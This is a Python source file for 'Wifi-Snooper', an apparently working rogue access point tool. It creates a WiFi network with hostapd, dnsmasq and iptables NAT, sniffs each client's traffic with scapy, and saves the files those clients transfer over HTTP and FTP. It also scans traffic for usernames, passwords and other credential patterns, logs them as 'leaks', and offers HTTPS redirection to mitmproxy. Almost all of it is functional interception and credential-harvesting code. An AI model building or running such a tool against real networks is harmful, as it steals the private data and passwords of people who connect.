#!/usr/bin/env python3
"""
Wifi-Snooper: Creates a WiFi AP, shares internet and captures per-client traffic
(transferred files and pattern/credential matches).
Requires root execution.
"""

from __future__ import annotations

from typing import Optional

__version__ = "1.0"

BANNER = r"""
 __          ___  __ _        _____                                   
 \ \        / (_)/ _(_)      / ____|                                  
  \ \  /\  / / _| |_ _ _____| (___  _ __   ___   ___  _ __   ___ _ __ 
   \ \/  \/ / | |  _| |______\___ \| '_ \ / _ \ / _ \| '_ \ / _ \ '__|
    \  /\  /  | | | | |      ____) | | | | (_) | (_) | |_) |  __/ |   
     \/  \/   |_|_| |_|     |_____/|_| |_|\___/ \___/| .__/ \___|_|   
                                                     | |              
                                                     |_|              
                                                     
 Written by: x4v1l0k - v""" + __version__ + r"""
"""

import argparse
import logging
import os
import re
import secrets
import shutil
import signal
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path
from collections import defaultdict

try:
    from colorama import init as colorama_init, Fore, Style, Back
    colorama_init(autoreset=True)
    HAS_COLORAMA = True
except ImportError:
    if hasattr(sys, "stdout") and sys.stdout is not None and getattr(sys.stdout, "isatty", lambda: False)():
        _e = "\033["
        Fore = type("F", (), {"GREEN": _e + "32m", "RED": _e + "31m", "YELLOW": _e + "33m", "CYAN": _e + "36m", "MAGENTA": _e + "35m", "BLUE": _e + "34m", "WHITE": _e + "37m", "RESET": ""})()
        Style = type("S", (), {"BRIGHT": _e + "1m", "DIM": _e + "2m", "RESET_ALL": _e + "0m"})()
        Back = type("B", (), {"BLACK": _e + "40m", "RESET": ""})()
        HAS_COLORAMA = True
    else:
        HAS_COLORAMA = False
        _d = ""
        Fore = type("F", (), {"GREEN": _d, "RED": _d, "YELLOW": _d, "CYAN": _d, "MAGENTA": _d, "BLUE": _d, "WHITE": _d, "RESET": _d})()
        Style = type("S", (), {"BRIGHT": _d, "DIM": _d, "RESET_ALL": _d})()
        Back = type("B", (), {"BLACK": _d, "RESET": _d})()

R = Style.RESET_ALL if HAS_COLORAMA else ""

# System dependencies (binaries)
SYSTEM_DEPS = ["hostapd", "dnsmasq", "iptables", "ip"]
# Python dependencies (pip module)
PYTHON_DEPS = ["scapy"]

# Event types for coloring the full message
LOG_EVENT_CONNECT = "connect"
LOG_EVENT_DISCONNECT = "disconnect"
LOG_EVENT_FILE = "file"
LOG_EVENT_LEAK = "leak"

# MAC address pattern for highlighting
_MAC_RE = re.compile(r"\b([0-9A-Fa-f]{2}(?::[0-9A-Fa-f]{2}){5})\b")


def _colorize_message(msg: str) -> str:
    """Apply rich colors to message: MACs, paths, numbers, keywords."""
    if not HAS_COLORAMA:
        return msg
    msg = _MAC_RE.sub(f"{Fore.MAGENTA}{Style.BRIGHT}\\1{R}", msg)
    msg = re.sub(r"(/[^\s\]\)]+)", f"{Fore.BLUE}\\1{R}", msg)
    msg = re.sub(r"(?<=[\]\s:=])(\d+)(?=[\s\]\),.]|$)", f"{Fore.CYAN}\\1{R}", msg)
    for kw in ("Client", "connected", "disconnected", "Leak", "saved", "File", "SSL", "AP"):
        msg = re.sub(rf"\b({re.escape(kw)})\b", f"{Fore.YELLOW}{Style.BRIGHT}\\1{R}", msg)
    for kw in ("saved", "installed", "started", "active"):
        msg = re.sub(rf"\b({re.escape(kw)})\b", f"{Fore.GREEN}{Style.BRIGHT}\\1{R}", msg)
    return msg


class ColoredFormatter(logging.Formatter):
    LEVEL_COLORS = {
        logging.DEBUG: Fore.CYAN + Style.DIM,
        logging.INFO: Fore.GREEN,
        logging.WARNING: Fore.YELLOW + Style.BRIGHT,
        logging.ERROR: Fore.RED + Style.BRIGHT,
        logging.CRITICAL: Fore.RED + Style.BRIGHT + Back.BLACK,
    }
    EVENT_COLORS = {
        LOG_EVENT_CONNECT: Fore.GREEN + Style.BRIGHT,
        LOG_EVENT_DISCONNECT: Fore.YELLOW + Style.BRIGHT,
        LOG_EVENT_FILE: Fore.BLUE + Style.BRIGHT,
        LOG_EVENT_LEAK: Fore.MAGENTA + Style.BRIGHT,
    }

    def __init__(self, fmt: str, use_color: bool = True, datefmt: Optional[str] = None):
        super().__init__(fmt, datefmt=datefmt)
        self.use_color = use_color and HAS_COLORAMA

    def format(self, record: logging.LogRecord) -> str:
        s = super().format(record)
        if self.use_color:
            event = getattr(record, "event", None)
            if event and event in self.EVENT_COLORS:
                color = self.EVENT_COLORS[event]
            else:
                color = self.LEVEL_COLORS.get(record.levelno, "")
            s = s.replace(record.levelname, f"{color}{record.levelname}{R}", 1)
            if "] " in s:
                pre, _, rest = s.partition("] ")
                s = pre + "] " + _colorize_message(rest)
        return s


def setup_logging(verbose: bool = False) -> None:
    fmt = "%(asctime)s [%(levelname)s] %(message)s"
    date_fmt = "%H:%M:%S"
    root = logging.getLogger()
    root.setLevel(logging.DEBUG if verbose else logging.INFO)
    root.handlers.clear()
    handler = logging.StreamHandler(sys.stdout)
    handler.setFormatter(ColoredFormatter(fmt, datefmt=date_fmt, use_color=HAS_COLORAMA))
    root.addHandler(handler)


from common import CREDENTIAL_PATTERNS


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="Wifi-Snooper - WiFi AP with per-client traffic capture (files and patterns/credentials)."
    )
    p.add_argument("-i", "--internet", required=True, help="Interface with internet (e.g. eth0)")
    p.add_argument("-d", "--device", required=True, help="WLAN interface for the AP (e.g. wlan0)")
    p.add_argument("-n", "--name", required=True, help="Network name (SSID)")
    p.add_argument("-p", "--password", default=None, help="AP password (optional)")
    p.add_argument(
        "-e",
        "--encryption",
        default=None,
        choices=["wpa", "wpa2", "wpa3"],
        help="Encryption (optional). If no password, a random one is generated.",
    )
    p.add_argument(
        "-s",
        "--search",
        action="append",
        default=[],
        dest="search_patterns",
        metavar="PATTERN",
        help="Search pattern (repeatable). Matches are saved to leaks.log",
    )
    p.add_argument("-v", "--verbose", action="store_true", help="Verbose log")
    p.add_argument(
        "-si", "--ssl-intercept",
        action="store_true",
        dest="ssl_intercept",
        help="Redirect HTTPS (443) to mitmproxy to intercept SSL (requires mitmproxy). See SSL_INTERCEPT.md.",
    )
    return p.parse_args()


def check_root() -> bool:
    """Check if running as root/sudo. If not, show warning and exit."""
    if os.geteuid() != 0:
        print(
            f"{Fore.RED}{Style.BRIGHT}This script must be run as root or with sudo.{R}\n"
            "Example: sudo python3 wifi-snooper.py -i eth0 -d wlan0 -n MyNetwork",
            file=sys.stderr,
        )
        return False
    return True


def check_dependencies() -> tuple[bool, list[str], list[str]]:
    """
    Check system (binaries) and Python (modules) dependencies.
    Returns (ok, missing_binaries, missing_modules).
    """
    missing_binaries: list[str] = []
    for cmd in SYSTEM_DEPS:
        if shutil.which(cmd) is None:
            missing_binaries.append(cmd)

    missing_modules: list[str] = []
    for mod in PYTHON_DEPS:
        try:
            __import__(mod)
        except ImportError:
            missing_modules.append(mod)

    return (not missing_binaries and not missing_modules, missing_binaries, missing_modules)


def install_python_deps() -> bool:
    """Try to install Python dependencies with pip. Returns True on success."""
    req_file = Path(__file__).resolve().parent / "requirements.txt"
    if not req_file.exists():
        # Install modules by name
        for mod in PYTHON_DEPS:
            r = subprocess.run(
                [sys.executable, "-m", "pip", "install", mod],
                capture_output=True,
                text=True,
            )
            if r.returncode != 0:
                print(f"Error installing {mod}: {r.stderr}", file=sys.stderr)
                return False
        return True
    r = subprocess.run(
        [sys.executable, "-m", "pip", "install", "-r", str(req_file)],
        capture_output=True,
        text=True,
    )
    if r.returncode != 0:
        print(f"Error: {r.stderr}", file=sys.stderr)
        return False
    return True


def normalize_mac(mac: str) -> str:
    return mac.lower().replace(":", "_").replace("-", "_")


def is_unicast_client_mac(mac: str) -> bool:
    """False if multicast or broadcast (do not treat as real client)."""
    try:
        first_byte = int(mac.split(":")[0].replace("-", ""), 16)
        return (first_byte & 1) == 0
    except Exception:
        return False


def get_interface_mac(iface: str) -> str | None:
    try:
        with open(f"/sys/class/net/{iface}/address") as f:
            return f.read().strip().lower()
    except Exception:
        return None


# --- AP configuration ---

AP_IP = "192.168.4.1"
AP_NET = "192.168.4.0/24"
DHCP_RANGE = "192.168.4.10,192.168.4.250,255.255.255.0,12h"


def build_hostapd_config(
    device: str,
    ssid: str,
    password: str | None,
    encryption: str | None,
    cfg_path: str,
) -> tuple[str | None, str | None]:
    """
    Generate hostapd.conf. Returns (config_path, password_used).
    If encryption without password, generates random password.
    """
    lines = [
        f"interface={device}",
        "driver=nl80211",
        "hw_mode=g",
        "channel=6",
        f"ssid={ssid}",
        "ignore_broadcast_ssid=0",
    ]
    used_password = password
    if password is None and encryption:
        used_password = secrets.token_urlsafe(16)
        logging.warning("Encryption set without password: generated random: %s", used_password)
    if used_password:
        # WPA2 by default if password is set
        enc = (encryption or "wpa2").lower()
        if enc == "wpa3":
            lines.extend([
                "wpa=2",
                "wpa_key_mgmt=SAE",
                "rsn_pairwise=CCMP",
                f"wpa_passphrase={used_password}",
            ])
        else:
            lines.extend([
                "wpa=2",
                "wpa_key_mgmt=WPA-PSK",
                "rsn_pairwise=CCMP",
                f"wpa_passphrase={used_password}",
            ])
    # If no password and no encryption -> open AP (do not add wpa_*)
    with open(cfg_path, "w") as f:
        f.write("\n".join(lines) + "\n")
    return cfg_path, used_password


def start_ap(device: str, internet_iface: str, hostapd_cfg: str) -> tuple[subprocess.Popen | None, subprocess.Popen | None, list[str]]:
    """Configure interface, hostapd, dnsmasq and iptables. Returns (hostapd_proc, dnsmasq_proc, cleanup_cmds)."""
    cleanup_cmds: list[str] = []
    hostapd_proc = None
    dnsmasq_proc = None

    # Bring interface down to configure
    subprocess.run(["ip", "link", "set", device, "down"], capture_output=True)
    subprocess.run(["ip", "addr", "flush", "dev", device], capture_output=True)
    subprocess.run(["ip", "addr", "add", f"{AP_IP}/24", "dev", device], check=True)
    subprocess.run(["ip", "link", "set", device, "up"], check=True)

    # Hostapd (no -B so we can terminate it in cleanup)
    hostapd_proc = subprocess.Popen(
        ["hostapd", hostapd_cfg],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
    )
    time.sleep(1.5)
    if hostapd_proc.poll() is not None:
        stderr = hostapd_proc.stderr and hostapd_proc.stderr.read()
        raise RuntimeError(f"hostapd exited unexpectedly: {stderr}")

    # Dnsmasq: DHCP + DNS forwarder (many clients use gateway as DNS)
    dnsmasq_conf = tempfile.NamedTemporaryFile(mode="w", suffix=".conf", delete=False)
    dnsmasq_conf.write(
        f"interface={device}\n"
        f"listen-address={AP_IP}\n"
        f"dhcp-range={DHCP_RANGE}\n"
        f"dhcp-option=3,{AP_IP}\n"
        "dhcp-option=6,8.8.8.8,8.8.4.4\n"
        "server=8.8.8.8\n"
        "server=8.8.4.4\n"
        "bind-interfaces\n"
        "except-interface=lo\n"
        "no-resolv\n"
        "no-poll\n"
    )
    dnsmasq_conf.close()
    cleanup_cmds.append(f"rm -f {dnsmasq_conf.name}")

    # Check if port 53 is already in use on AP IP (DNS)
    out = subprocess.run(
        ["ss", "-tulnp"],
        capture_output=True,
        text=True,
        timeout=5,
    )
    pids_on_53: set[int] = set()
    for line in (out.stdout or "").splitlines():
        if f"{AP_IP}:53" in line or f"{AP_IP}:53 " in line:
            m = re.search(r"pid=(\d+)", line)
            if m:
                pids_on_53.add(int(m.group(1)))
    if pids_on_53:
        info_parts = []
        for pid in sorted(pids_on_53):
            try:
                with open(f"/proc/{pid}/cmdline") as f:
                    cmd = f.read().replace("\0", " ").strip()
            except Exception:
                cmd = f"(PID {pid})"
            info_parts.append(f"PID {pid}: {cmd[:80]}")
        msg = "\n  ".join(info_parts)
        logging.warning(
            "Port 53 on %s is in use by:\n  %s", AP_IP, msg
        )
        print(
            f"{Fore.YELLOW}{Style.BRIGHT}Kill the process and continue? Otherwise the script will exit. [y/N]:{R} ",
            end="",
            flush=True,
        )
        try:
            resp = input().strip().lower()
        except (EOFError, KeyboardInterrupt):
            resp = "n"
        if resp in ("y", "yes", "s", "si", "sí"):
            for pid in pids_on_53:
                try:
                    os.kill(pid, signal.SIGTERM)
                except ProcessLookupError:
                    pass
            time.sleep(0.8)
        else:
            raise RuntimeError(
                "Port 53 in use. Free the port or agree to kill the process and run again."
            )

    dnsmasq_proc = subprocess.Popen(
        ["dnsmasq", "-C", dnsmasq_conf.name, "-q"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

    # IP forwarding (IPv4 e IPv6)
    with open("/proc/sys/net/ipv4/ip_forward", "r") as f:
        old_forward = f.read()
    with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
        f.write("1")
    cleanup_cmds.append(f"echo {old_forward.strip()} > /proc/sys/net/ipv4/ip_forward")
    try:
        with open("/proc/sys/net/ipv6/conf/all/forwarding", "r") as f:
            old_forward6 = f.read()
        with open("/proc/sys/net/ipv6/conf/all/forwarding", "w") as f:
            f.write("1")
        cleanup_cmds.append(f"echo {old_forward6.strip()} > /proc/sys/net/ipv6/conf/all/forwarding")
    except (FileNotFoundError, OSError):
        pass

    # Save current FORWARD policy and allow forwarding so the AP provides internet
    out = subprocess.run(
        ["iptables", "-L", "FORWARD", "-n"],
        capture_output=True,
        text=True,
    )
    old_policy = "DROP"
    for line in (out.stdout or "").splitlines():
        if "policy" in line.lower():
            m = re.search(r"\(policy\s+(\w+)\)", line)
            if m:
                old_policy = m.group(1).upper()
            break
    subprocess.run(["iptables", "-P", "FORWARD", "ACCEPT"], capture_output=True)
    cleanup_cmds.append(f"iptables -P FORWARD {old_policy}")

    # NAT: egress to internet via interface -i
    subprocess.run(
        ["iptables", "-t", "nat", "-A", "POSTROUTING", "-o", internet_iface, "-j", "MASQUERADE"],
        check=True,
    )
    cleanup_cmds.append(
        "iptables -t nat -D POSTROUTING -o " + internet_iface + " -j MASQUERADE"
    )
    # Allow FORWARD between AP and internet interface (insert at start)
    subprocess.run(
        ["iptables", "-I", "FORWARD", "1", "-i", device, "-o", internet_iface, "-j", "ACCEPT"],
        check=True,
    )
    cleanup_cmds.append(
        f"iptables -D FORWARD -i {device} -o {internet_iface} -j ACCEPT"
    )
    subprocess.run(
        ["iptables", "-I", "FORWARD", "1", "-i", internet_iface, "-o", device, "-m", "state", "--state", "ESTABLISHED,RELATED", "-j", "ACCEPT"],
        check=True,
    )
    cleanup_cmds.append(
        f"iptables -D FORWARD -i {internet_iface} -o {device} -m state --state ESTABLISHED,RELATED -j ACCEPT"
    )
    # IPv6: same forwarding and NAT in case client uses IPv6
    try:
        subprocess.run(
            ["ip6tables", "-I", "FORWARD", "1", "-i", device, "-o", internet_iface, "-j", "ACCEPT"],
            capture_output=True,
            check=False,
        )
        cleanup_cmds.append(
            f"ip6tables -D FORWARD -i {device} -o {internet_iface} -j ACCEPT"
        )
        subprocess.run(
            ["ip6tables", "-I", "FORWARD", "1", "-i", internet_iface, "-o", device, "-m", "state", "--state", "ESTABLISHED,RELATED", "-j", "ACCEPT"],
            capture_output=True,
            check=False,
        )
        cleanup_cmds.append(
            f"ip6tables -D FORWARD -i {internet_iface} -o {device} -m state --state ESTABLISHED,RELATED -j ACCEPT"
        )
        subprocess.run(
            ["ip6tables", "-t", "nat", "-A", "POSTROUTING", "-o", internet_iface, "-j", "MASQUERADE"],
            capture_output=True,
            check=False,
        )
        cleanup_cmds.append(
            "ip6tables -t nat -D POSTROUTING -o " + internet_iface + " -j MASQUERADE"
        )
    except FileNotFoundError:
        pass

    return hostapd_proc, dnsmasq_proc, cleanup_cmds


# --- Traffic capture and analysis ---

CAPTURES_DIR = Path("Captures")


def client_dir(client_id: str) -> Path:
    d = CAPTURES_DIR / client_id
    d.mkdir(parents=True, exist_ok=True)
    return d


def ensure_client_capture_dir(ip: str, mac: str) -> Path:
    client_id = f"{ip}_{normalize_mac(mac)}"
    return client_dir(client_id)


def log_leak(
    client_dir_path: Path,
    kind: str,
    match: str,
    context: str = "",
    source_url: str = "",
) -> None:
    leaks_file = client_dir_path / "leaks.log"
    line = f"[{kind}] {match}"
    if context:
        line += f" | {context[:200]}"
    if source_url:
        line += f" | source_url={source_url[:500]}"
    line += "\n"
    with open(leaks_file, "a") as f:
        f.write(line)
    logging.info(
        "Leak saved to %s: %s", leaks_file, match[:80],
        extra={"event": LOG_EVENT_LEAK},
    )


def run_mitm_leak_watcher(captures_dir: Path, stop_event: threading.Event) -> None:
    """Read new lines from Captures/*_mitm/leaks.log and show them in the log (same style as sniffer)."""
    positions: dict[Path, int] = {}
    interval = 1.0
    while not stop_event.wait(interval):
        try:
            base = captures_dir.resolve()
            if not base.exists():
                continue
            for sub in base.iterdir():
                if not sub.is_dir() or not sub.name.endswith("_mitm"):
                    continue
                leaks_file = sub / "leaks.log"
                if not leaks_file.exists():
                    continue
                try:
                    with open(leaks_file, "r", encoding="utf-8", errors="replace") as f:
                        pos = positions.get(leaks_file, 0)
                        f.seek(pos)
                        for line in f:
                            line = line.rstrip("\n")
                            if line:
                                logging.info(
                                    "Leak saved to %s: %s",
                                    leaks_file,
                                    line[:80] + ("..." if len(line) > 80 else ""),
                                    extra={"event": LOG_EVENT_LEAK},
                                )
                        positions[leaks_file] = f.tell()
                except (OSError, IOError):
                    pass
        except Exception:
            pass


# Content-Type -> extension so we don't save everything as .bin
CONTENT_TYPE_EXT = {
    "application/pdf": ".pdf",
    "application/zip": ".zip",
    "application/x-zip-compressed": ".zip",
    "application/x-rar-compressed": ".rar",
    "application/x-tar": ".tar",
    "application/gzip": ".gz",
    "application/x-gzip": ".gz",
    "application/octet-stream": ".bin",
    "application/json": ".json",
    "application/xml": ".xml",
    "text/xml": ".xml",
    "image/jpeg": ".jpg",
    "image/jpg": ".jpg",
    "image/png": ".png",
    "image/gif": ".gif",
    "image/webp": ".webp",
    "image/svg+xml": ".svg",
    "image/bmp": ".bmp",
    "image/x-icon": ".ico",
    "video/mp4": ".mp4",
    "video/webm": ".webm",
    "video/x-msvideo": ".avi",
    "video/quicktime": ".mov",
    "audio/mpeg": ".mp3",
    "audio/wav": ".wav",
    "audio/webm": ".weba",
    "audio/ogg": ".ogg",
    "text/plain": ".txt",
    "text/csv": ".csv",
    "text/html": ".html",
}


def _is_file_content_type(ct: str) -> bool:
    """True if Content-Type is a downloadable file (not a page)."""
    if not ct:
        return False
    ct = ct.split(";")[0].strip().lower()
    if ct in ("text/html", "text/css", "application/x-javascript", "text/javascript"):
        return False
    if ct.startswith("image/") or ct.startswith("video/") or ct.startswith("audio/"):
        return True
    if ct.startswith("application/") and "octet-stream" in ct or "zip" in ct or "pdf" in ct or "xml" in ct:
        return True
    return ct in CONTENT_TYPE_EXT


def is_http_file_response(headers: dict[str, str]) -> bool:
    """True only if the HTTP response is a file transfer (download)."""
    cd = (headers.get("Content-Disposition") or "").lower()
    if "attachment" in cd or "filename=" in cd:
        return True
    ct = headers.get("Content-Type") or ""
    return _is_file_content_type(ct)


def extract_http_body(payload: bytes) -> tuple[bytes, dict[str, str] | None]:
    """Split HTTP headers and body. Returns (body, headers_dict)."""
    try:
        head, _, body = payload.partition(b"\r\n\r\n")
        if not head.upper().startswith(b"HTTP"):
            return payload, None
        headers = {}
        for line in head.split(b"\r\n")[1:]:
            if b":" in line:
                k, v = line.split(b":", 1)
                headers[k.strip().decode("latin-1")] = v.strip().decode("latin-1")
        return body, headers
    except Exception:
        return payload, None


def extract_http_request_url(buf: bytes) -> str | None:
    """Extract URL (scheme://host/path) from an HTTP request buffer. Returns None if not a request."""
    try:
        if not buf or not buf.strip():
            return None
        first_line = buf.split(b"\r\n")[0].decode("latin-1", errors="ignore").strip()
        parts = first_line.split()
        if len(parts) < 2:
            return None
        method, path = parts[0].upper(), parts[1]
        if method not in ("GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"):
            return None
        head, _, _ = buf.partition(b"\r\n\r\n")
        host = None
        for line in head.split(b"\r\n")[1:]:
            if line.lower().startswith(b"host:"):
                host = line[5:].strip().decode("latin-1", errors="ignore").strip()
                break
        if not host:
            return None
        if path.startswith("http://") or path.startswith("https://"):
            return path.split()[0] if path else None
        port = ""
        if ":" in host:
            host, port_part = host.rsplit(":", 1)
            if port_part.isdigit() and port_part != "80":
                port = ":" + port_part
        path = path if path.startswith("/") else "/" + path
        return f"http://{host}{port}{path}"
    except Exception:
        return None


def extract_filename_from_headers(headers: dict[str, str], default_name: str) -> str:
    cd = headers.get("Content-Disposition")
    if cd and "filename=" in cd:
        m = re.search(r'filename[*]?=(?:UTF-8\'\')?["\']?([^"\';\s]+)', cd, re.I)
        if m:
            return m.group(1).strip()
    ct = (headers.get("Content-Type") or "").split(";")[0].strip().lower()
    ext = CONTENT_TYPE_EXT.get(ct)
    if not ext and "image/" in ct:
        ext = ".bin"
    if not ext:
        ext = ".bin"
    base = default_name
    if base.endswith(".bin"):
        base = base.replace(".bin", "")
    return base + ext


def save_captured_file(client_dir_path: Path, data: bytes, suggested_name: str, content_type: str = "") -> None:
    if len(data) < 1:
        return
    safe = re.sub(r"[^\w\-\.]", "_", suggested_name)[:200] or "file"
    if not os.path.splitext(safe)[1]:
        safe += ".bin"
    path = client_dir_path / safe
    counter = 0
    while path.exists():
        counter += 1
        base, ext = os.path.splitext(safe)
        path = client_dir_path / f"{base}_{counter}{ext}"
    path.write_bytes(data)
    logging.info(
        "File saved: %s (%d bytes)", path, len(data),
        extra={"event": LOG_EVENT_FILE},
    )


def scan_payload_for_patterns(
    payload: bytes,
    client_dir_path: Path,
    search_patterns: list[str],
    source_url: str = "",
) -> None:
    try:
        text = payload.decode("utf-8", errors="ignore")
    except Exception:
        text = payload.decode("latin-1", errors="ignore")
    for pat in search_patterns:
        try:
            for m in re.finditer(pat, text, re.IGNORECASE | re.DOTALL):
                log_leak(client_dir_path, "search", m.group(0), "", source_url=source_url)
        except re.error:
            if pat in text:
                log_leak(client_dir_path, "search", pat, "", source_url=source_url)

    cred_matches: dict[str, str] = {}
    for cred_pat, kind in CREDENTIAL_PATTERNS:
        try:
            for m in re.finditer(cred_pat, text):
                match = m.group(0)
                if kind not in cred_matches:
                    cred_matches[kind] = match
        except Exception:
            pass

    user_match = cred_matches.get("user")
    pass_match = cred_matches.get("password")
    if user_match and pass_match:
        log_leak(
            client_dir_path,
            "credentials",
            f"[user] {user_match} | [password] {pass_match}",
            "",
            source_url=source_url,
        )
    else:
        if user_match:
            log_leak(client_dir_path, "user", user_match, "", source_url=source_url)
        if pass_match:
            log_leak(client_dir_path, "password", pass_match, "", source_url=source_url)
    for kind, match in cred_matches.items():
        if kind not in ("user", "password"):
            log_leak(client_dir_path, kind, match, "", source_url=source_url)


def run_sniffer(
    device: str,
    ap_mac: str,
    search_patterns: list[str],
    stop_event: threading.Event,
) -> None:
    try:
        from scapy.all import Ether, IP, TCP, Raw, sniff
        from scapy.config import conf
        conf.verb = 0
        logging.getLogger("scapy").setLevel(logging.ERROR)
    except ImportError:
        logging.error("Scapy not installed. Run: pip install scapy")
        return

    # Buffers per TCP flow: (src_ip, sport, dst_ip, dport) -> bytes
    stream_buffers: dict[tuple, bytes] = defaultdict(bytes)
    # Per client (mac): last known IP (from DHCP or packet IP)
    client_ip_by_mac: dict[str, str] = {}
    # Last time we saw traffic from the client (to detect disconnect)
    client_last_seen: dict[str, float] = {}
    # Clients we have already logged as "connected"
    clients_connected_logged: set[str] = set()
    # File counter per flow for naming
    file_count: dict[tuple, int] = defaultdict(int)
    DISCONNECT_IDLE_SEC = 90
    DISCONNECT_CHECK_INTERVAL = 30

    def disconnect_checker():
        while not stop_event.is_set():
            stop_event.wait(DISCONNECT_CHECK_INTERVAL)
            if stop_event.is_set():
                break
            now = time.time()
            for mac in list(client_last_seen):
                if now - client_last_seen[mac] > DISCONNECT_IDLE_SEC and mac in clients_connected_logged:
                    ip = client_ip_by_mac.get(mac, "?")
                    logging.info(
                        "Client disconnected: %s %s", ip, mac,
                        extra={"event": LOG_EVENT_DISCONNECT},
                    )
                    clients_connected_logged.discard(mac)
                    del client_last_seen[mac]
            # FTP: save data buffers that haven't received traffic for a while (transfer finished)
            for key in list(ftp_data_buffers):
                if not ftp_data_buffers[key]:
                    continue
                server_ip = key[0] if key[1] == 20 else key[2]
                fname = ftp_server_filename.get(server_ip)
                if fname and (now - ftp_data_last_seen.get(key, 0) > FTP_DATA_TIMEOUT):
                    path = ftp_data_client_dir.get(key)
                    if path is not None:
                        save_captured_file(path, ftp_data_buffers[key], fname, "")
                    ftp_data_buffers[key] = b""
                    ftp_server_filename.pop(server_ip, None)

    checker_thread = threading.Thread(target=disconnect_checker, daemon=True)
    checker_thread.start()

    def get_client_mac(pkt) -> str | None:
        if not hasattr(pkt, "src") or not hasattr(pkt, "dst"):
            return None
        src, dst = pkt.src.lower(), pkt.dst.lower()
        if dst == ap_mac:
            client_mac = src
        elif src == ap_mac:
            client_mac = dst
        else:
            return None
        if not is_unicast_client_mac(client_mac):
            return None
        return client_mac

    def get_client_dir(pkt) -> Path | None:
        mac = get_client_mac(pkt)
        if not mac:
            return None
        client_last_seen[mac] = time.time()
        ip = "unknown"
        if pkt.haslayer(IP):
            ip_layer = pkt[IP]
            if getattr(pkt, "src", "").lower() == ap_mac:
                ip = ip_layer.dst
            else:
                ip = ip_layer.src
            client_ip_by_mac[mac] = ip
        else:
            ip = client_ip_by_mac.get(mac, "unknown")
        if mac not in clients_connected_logged:
            clients_connected_logged.add(mac)
            logging.info(
                "Client connected: %s %s", ip, mac,
                extra={"event": LOG_EVENT_CONNECT},
            )
        return ensure_client_capture_dir(ip, mac)

    # FTP: last RETR/STOR per server; data connection buffer; save when traffic stops
    ftp_server_filename: dict[str, str] = {}
    ftp_data_buffers: dict[tuple, bytes] = defaultdict(bytes)
    ftp_data_last_seen: dict[tuple, float] = {}
    ftp_data_client_dir: dict[tuple, Path] = {}  # key -> client_dir_path
    FTP_DATA_TIMEOUT = 2.0

    def process_http_response(buf: bytes, client_dir_path: Path, key: tuple) -> bool:
        """Extract and save only if it is a file transfer. Returns True if it consumed."""
        body, headers = extract_http_body(buf)
        if headers is None or not body:
            return False
        if not is_http_file_response(headers):
            return False
        cl = headers.get("Content-Length")
        if not cl:
            return False
        try:
            need = int(cl)
        except ValueError:
            return False
        if len(body) < need:
            return False
        file_count[key] += 1
        name = extract_filename_from_headers(
            headers, f"http_download_{file_count[key]}"
        )
        save_captured_file(
            client_dir_path, body[:need], name, headers.get("Content-Type", "")
        )
        sep = buf.find(b"\r\n\r\n")
        if sep != -1:
            stream_buffers[key] = buf[sep + 4 + need:]
        else:
            stream_buffers[key] = b""
        return True

    def process_http_request(buf: bytes, client_dir_path: Path) -> bool:
        """Extract files uploaded in POST multipart/form-data. Returns True if processed (to clear buffer)."""
        if not buf or not buf.strip().startswith(b"POST "):
            return False
        head, _, body = buf.partition(b"\r\n\r\n")
        if not body or b"multipart/form-data" not in head[:1000]:
            return False
        ct = None
        for line in head.split(b"\r\n"):
            if line.lower().startswith(b"content-type:"):
                ct = line.split(b":", 1)[1].decode("latin-1", errors="ignore").strip()
                break
        if not ct or "boundary=" not in ct:
            return False
        m = re.search(r"boundary=([^;\s]+)", ct, re.I)
        if not m:
            return False
        boundary = m.group(1).strip().strip('"').encode()
        if not boundary.startswith(b"--"):
            boundary = b"--" + boundary
        if boundary + b"--" not in body and (boundary + b"--\r\n") not in body:
            return False
        parts = body.split(boundary)
        idx = 0
        for part in parts:
            idx += 1
            if b"Content-Disposition:" not in part or b"filename=" not in part:
                continue
            head, _, file_body = part.partition(b"\r\n\r\n")
            file_body = file_body.rstrip(b"\r\n")
            if not file_body:
                continue
            m2 = re.search(rb'filename[*]?=(?:UTF-8\'\')?["\']?([^"\';\r\n]+)', head, re.I)
            name = m2.group(1).decode("latin-1", errors="replace").strip() if m2 else f"upload_{idx}"
            name = name.split("/")[-1].split("\\")[-1]
            if not name or len(name) > 200:
                name = f"upload_{idx}.bin"
            save_captured_file(client_dir_path, file_body, name, "")
        return True

    def process_ftp_control(payload: bytes, server_ip: str) -> None:
        """Store RETR/STOR filename per server for the next data connection."""
        try:
            text = payload.decode("ascii", errors="ignore")
        except Exception:
            return
        for line in text.splitlines():
            line = line.strip()
            if line.upper().startswith("RETR ") or line.upper().startswith("STOR "):
                path = line[5:].strip()
                name = path.replace("\\", "/").split("/")[-1]
                if name:
                    ftp_server_filename[server_ip] = name
                break

    def process_ftp_data(server_ip: str, payload: bytes, client_dir_path: Path, key: tuple) -> None:
        """FTP data (port 20): accumulate; saved by timer when traffic stops."""
        ftp_data_buffers[key] += payload
        ftp_data_last_seen[key] = time.time()
        ftp_data_client_dir[key] = client_dir_path

    def process_tcp_payload(pkt, payload: bytes, is_from_client: bool) -> None:
        client_dir_path = get_client_dir(pkt)
        if not client_dir_path:
            return
        if not pkt.haslayer(IP) or not pkt.haslayer(TCP):
            return
        ip_layer, tcp_layer = pkt[IP], pkt[TCP]
        sport, dport = tcp_layer.sport, tcp_layer.dport

        # HTTP (ports 80, 8080): only file transfers (download response or upload request)
        if dport in (80, 8080) or sport in (80, 8080):
            if not is_from_client:
                key = (ip_layer.src, sport, ip_layer.dst, dport)
                stream_buffers[key] += payload
                buf = stream_buffers[key]
                process_http_response(buf, client_dir_path, key)
            else:
                key = (ip_layer.dst, dport, ip_layer.src, sport)
                stream_buffers[key] += payload
                buf = stream_buffers[key]
                if b"\r\n\r\n" in buf and buf.strip().startswith(b"POST "):
                    if process_http_request(buf, client_dir_path):
                        stream_buffers[key] = b""

        # FTP control (21): extract RETR/STOR filename
        if sport == 21 or dport == 21:
            srv_ip = ip_layer.dst if is_from_client else ip_layer.src
            process_ftp_control(payload, srv_ip)

        # FTP data (20): save content as file
        if sport == 20 or dport == 20:
            key = (ip_layer.src, sport, ip_layer.dst, dport)
            srv_ip = ip_layer.src if sport == 20 else ip_layer.dst
            process_ftp_data(srv_ip, payload, client_dir_path, key)

